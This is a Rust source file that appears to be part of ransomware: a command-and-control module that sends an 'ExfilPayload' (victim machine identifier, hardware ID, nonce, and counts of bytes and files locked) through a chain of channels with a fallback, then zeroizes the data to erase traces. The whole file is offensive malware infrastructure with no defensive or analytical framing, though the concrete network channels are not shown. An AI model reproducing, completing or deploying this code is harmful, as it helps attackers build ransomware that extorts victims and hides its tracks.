use std::path::PathBuf;
use zeroize::Zeroize;

#[derive(Clone, Copy, PartialEq, Eq, Hash)]
pub enum ChannelError {
    Connection,
    Timeout,
    RateLimited,
    InvalidConfig,
    Other,
}

pub trait Channel: Send + Sync {
    fn name(&self) -> &'static str;
    fn send(&self, payload: &ExfilPayload) -> Result<(), ChannelError>;
    fn validate(&self) -> Result<(), ChannelError>;
    fn destroy(&mut self) {}
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Counter {
    pub data_size: u64,
    pub files_locked: u64,
}

impl Counter {
    pub fn new() -> Self {
        Counter {
            data_size: 0,
            files_locked: 0,
        }
    }

    pub fn increment(&mut self, size: u64) {
        self.data_size += size;
        self.files_locked += 1;
    }
}

impl Default for Counter {
    fn default() -> Self {
        Self::new()
    }
}

#[derive(Debug, Clone)]
pub struct ExfilPayload {
    pub machine_identifier: String,
    pub machine_hardware_id: String,
    pub counter: Counter,
    pub nonce_hex: String,
}

impl ExfilPayload {
    pub fn destroy(&mut self) {
        self.machine_identifier.zeroize();
        self.machine_hardware_id.zeroize();
        self.nonce_hex.zeroize();
        self.counter.data_size = 0;
        self.counter.files_locked = 0;
    }
}

impl Drop for ExfilPayload {
    fn drop(&mut self) {
        self.destroy();
    }
}

pub struct C2 {
    channels: Vec<Box<dyn Channel>>,
    fallback: Option<Box<dyn Channel>>,
}

impl C2 {
    pub fn new() -> Self {
        C2 {
            channels: Vec::new(),
            fallback: None,
        }
    }

    pub fn with(mut self, channel: Box<dyn Channel>) -> Self {
        self.channels.push(channel);
        self
    }

    pub fn fallback(mut self, channel: Box<dyn Channel>) -> Self {
        self.fallback = Some(channel);
        self
    }

    pub fn send(&self, payload: &ExfilPayload) -> Option<()> {
        let mut connection_failures: u8 = 0;

        for ch in &self.channels {
            if ch.validate().is_err() {
                continue;
            }

            match ch.send(payload) {
                Ok(()) => return Some(()),
                Err(ChannelError::Connection) => {
                    connection_failures += 1;
                    if connection_failures >= 2 {
                        return self.run_fallback(payload);
                    }
                }
                Err(_) => {}
            }
        }

        self.run_fallback(payload)
    }

    fn run_fallback(&self, payload: &ExfilPayload) -> Option<()> {
        let fb = self.fallback.as_ref()?;
        if fb.validate().is_err() {
            return None;
        }
        fb.send(payload).ok()
    }

    pub fn destroy(&mut self) {
        for ch in &mut self.channels {
            ch.destroy();
        }
        if let Some(fb) = &mut self.fallback {
            fb.destroy();
        }
        self.channels.clear();
        self.fallback = None;
    }
}

impl Default for C2 {
    fn default() -> Self {
        Self::new()
    }
}